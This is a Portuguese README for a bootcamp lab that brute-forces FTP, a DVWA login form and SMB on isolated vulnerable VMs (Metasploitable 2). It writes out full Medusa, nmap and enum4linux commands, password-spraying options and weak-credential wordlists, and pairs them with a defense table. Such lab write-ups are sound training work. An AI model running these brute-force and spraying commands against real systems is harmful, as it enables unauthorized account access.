<div align="center">

# 🔐 Força Bruta na Prática — Kali Linux × Medusa

**Laboratório de segurança ofensiva em ambiente isolado**, reproduzindo ataques de força bruta contra três superfícies diferentes — **FTP**, **formulário web (DVWA)** e **SMB** — com enumeração de usuários, coleta de evidências e um plano de defesa para cada ponto explorado.

![Kali Linux](https://img.shields.io/badge/Kali_Linux-2026.3-557C94?logo=kalilinux&logoColor=white)
![Medusa](https://img.shields.io/badge/Medusa-v2.3-8B0000)
![Metasploitable 2](https://img.shields.io/badge/Alvo-Metasploitable_2-444)
![Ambiente](https://img.shields.io/badge/Rede-host--only-2E7D32)
![DIO](https://img.shields.io/badge/Formação-Cybersecurity_DIO-E60023)

</div>

> 📄 **Relatório completo (PDF)** com todas as capturas de tela e o passo a passo detalhado:
> [`Relatorio_Forca_Bruta_Kali_Medusa.pdf`](./Relatorio_Forca_Bruta_Kali_Medusa.pdf)

---

## 📌 Visão geral

Este repositório é o portfólio técnico de um desafio da **Formação em Cybersecurity da DIO**. A proposta foi montar um cenário realista de empresa mal configurada e demonstrar, de ponta a ponta, como senhas fracas e serviços expostos viram porta de entrada — e, principalmente, **o que fazer para fechar essas portas**.

> ⚠️ **Compromisso ético.** Cada teste descrito aqui rodou contra máquinas propositalmente vulneráveis (**Metasploitable 2** e **DVWA**), em uma **rede host-only** no VirtualBox, totalmente sem saída para a internet. Técnicas de força bruta só podem ser usadas em sistemas com **autorização expressa**. Usá-las contra terceiros sem permissão é crime no Brasil (Leis 12.737/2012 e 14.155/2021).

---

## 🧭 O que você vai encontrar

| Etapa | Serviço / Alvo | Ferramenta |
|:--|:--|:--|
| Reconhecimento e varredura | Rede e portas | `ip a`, `nmap` |
| Força bruta por dicionário | FTP (porta 21) | `medusa -M ftp` |
| Ataque a formulário de login | Web / DVWA (porta 80) | `medusa -M http` |
| Enumeração de contas | SMB (portas 139/445) | `enum4linux` |
| Password spraying | SMB | `medusa -M smbnt` |
| Validação do acesso | FTP e SMB | `ftp`, `smbclient` |

---

## 🧪 Ambiente montado

| Máquina | Papel | Detalhes |
|:--|:--|:--|
| **Kali Linux 2026.3** | Atacante | Nmap, Medusa, smbclient, enum4linux |
| **Metasploitable 2** | Alvo vulnerável | `192.168.56.101` — FTP, SSH, HTTP, SMB |
| **Rede host-only** | Isolamento | `192.168.56.0/24`, sem acesso à internet |

---

## 🗺️ Fluxo do ataque

```text
  Reconhecimento        Varredura            Exploração                Validação
 ┌──────────────┐   ┌──────────────┐   ┌─────────────────────┐   ┌──────────────┐
 │  ip a / ping │ → │   nmap -sV   │ → │  Medusa: FTP · Web  │ → │  ftp /       │
 │  mesma rede  │   │  portas/serv │   │  enum4linux + SMB   │   │  smbclient   │
 └──────────────┘   └──────────────┘   └─────────────────────┘   └──────────────┘
```

1. **Reconhecimento** — confirmar que Kali e alvo estão na mesma sub-rede (`ip a`).
2. **Varredura** — mapear portas e versões com `nmap -n -sV` (a flag `-n` evita o erro de resolução DNS).
3. **FTP** — força bruta por dicionário com Medusa e validação manual via cliente `ftp`.
4. **Web (DVWA)** — Medusa no módulo HTTP, simulando requisições POST no formulário de login.
5. **SMB** — enumeração de contas com `enum4linux` (sessão nula) e **password spraying** com Medusa.
6. **Validação** — confirmar o acesso real com `smbclient -L`.

---

## 🔎 Portas encontradas (Nmap)

```bash
nmap -n -sV -p 21,22,80,139,445 192.168.56.101
```

| Porta | Serviço | Versão |
|:--|:--|:--|
| 21/tcp | FTP | vsFTPd 2.3.4 |
| 22/tcp | SSH | OpenSSH 4.7p1 Debian 8ubuntu1 |
| 80/tcp | HTTP | Apache httpd 2.2.8 (Ubuntu) DAV/2 |
| 139 · 445/tcp | NetBIOS-SSN / SMB | Samba smbd 3.X – 4.X (WORKGROUP) |

---

## 🧰 Comandos usados

```bash
# 1) Reconhecimento e varredura
ip a
nmap -n -sV -p 21,22,80,139,445 192.168.56.101

# 2) Força bruta em FTP
medusa -h 192.168.56.101 -U wordlists/users_ftp.txt -P wordlists/pass_ftp_web.txt -M ftp -t 6
ftp 192.168.56.101                       # validação manual

# 3) Força bruta no formulário web (DVWA)
medusa -h 192.168.56.101 -U wordlists/users_ftp.txt -p wordlists/pass_ftp_web.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6

# 4) Enumeração de usuários via sessão nula SMB
enum4linux -a 192.168.56.101 | tee enum4_output.txt

# 5) Password spraying em SMB
medusa -h 192.168.56.101 -U wordlists/smb_users.txt -P wordlists/smb_senhas_spray.txt -M smbnt -t 2 -T 50
smbclient -L //192.168.56.101 -U msfadmin   # validação manual
```

> **Resultado-chave:** credencial `msfadmin / msfadmin` recuperada no FTP e no SMB, e múltiplos logins válidos (`root`, `admin`, `msfadmin`) no formulário da DVWA — tudo por causa de senhas fracas e serviços sem proteção contra automação.

---

## 📁 Wordlists (`/wordlists`)

Listas curtas, só com credenciais fracas/padrão, feitas para o laboratório. Em um teste real, o Kali já traz a `rockyou.txt` em `/usr/share/wordlists/`.

| Arquivo | Uso | Conteúdo |
|:--|:--|:--|
| [`users_ftp.txt`](./wordlists/users_ftp.txt) | FTP (`-U`) | user, msfadmin, admin, root |
| [`pass_ftp_web.txt`](./wordlists/pass_ftp_web.txt) | FTP e DVWA (`-P` / `-p`) | 123456, password, qwerty, msfadmin |
| [`smb_users.txt`](./wordlists/smb_users.txt) | Spraying SMB (`-U`) | user, msfadmin, service |
| [`smb_senhas_spray.txt`](./wordlists/smb_senhas_spray.txt) | Spraying SMB (`-P`) | password, 123456, Welcome123, msfadmin |

---

## 🛡️ Como se defender

| Superfície | Medidas de proteção |
|:--|:--|
| **FTP** | Trocar por SFTP/FTPS · senhas fortes e únicas · `fail2ban` para limitar tentativas · restringir por IP/firewall |
| **Login web** | Bloqueio progressivo de conta · CAPTCHA após erros · *rate limiting* · **MFA** |
| **SMB / Samba** | Desativar sessões nulas · manter o Samba atualizado · restringir compartilhamentos · política de senha forte |
| **Geral** | Monitorar logs com SIEM/IDS · segmentar a rede · menor privilégio · pentests periódicos em ambiente controlado |

---

## 💡 O que ficou de aprendizado

Credenciais fracas somadas a serviços mal configurados — sessão nula no SMB, formulário sem defesa contra automação, FTP sem controle de tentativas — tornam a força bruta rápida e eficaz. A contramedida não é uma só: é a soma de **senha forte + bloqueio de conta + MFA + monitoramento contínuo**.

---

## 🗂️ Estrutura do repositório

```text
.
├── README.md
├── Relatorio_Forca_Bruta_Kali_Medusa.pdf
└── wordlists/
    ├── users_ftp.txt
    ├── pass_ftp_web.txt
    ├── smb_users.txt
    └── smb_senhas_spray.txt
```

---

<div align="center">

Projeto desenvolvido na **[Formação em Cybersecurity da DIO](https://www.dio.me/)** · Bootcamp Santander Cibersegurança
Laboratório executado 100% em ambiente isolado (VirtualBox · rede host-only) com VMs propositalmente vulneráveis.

</div>
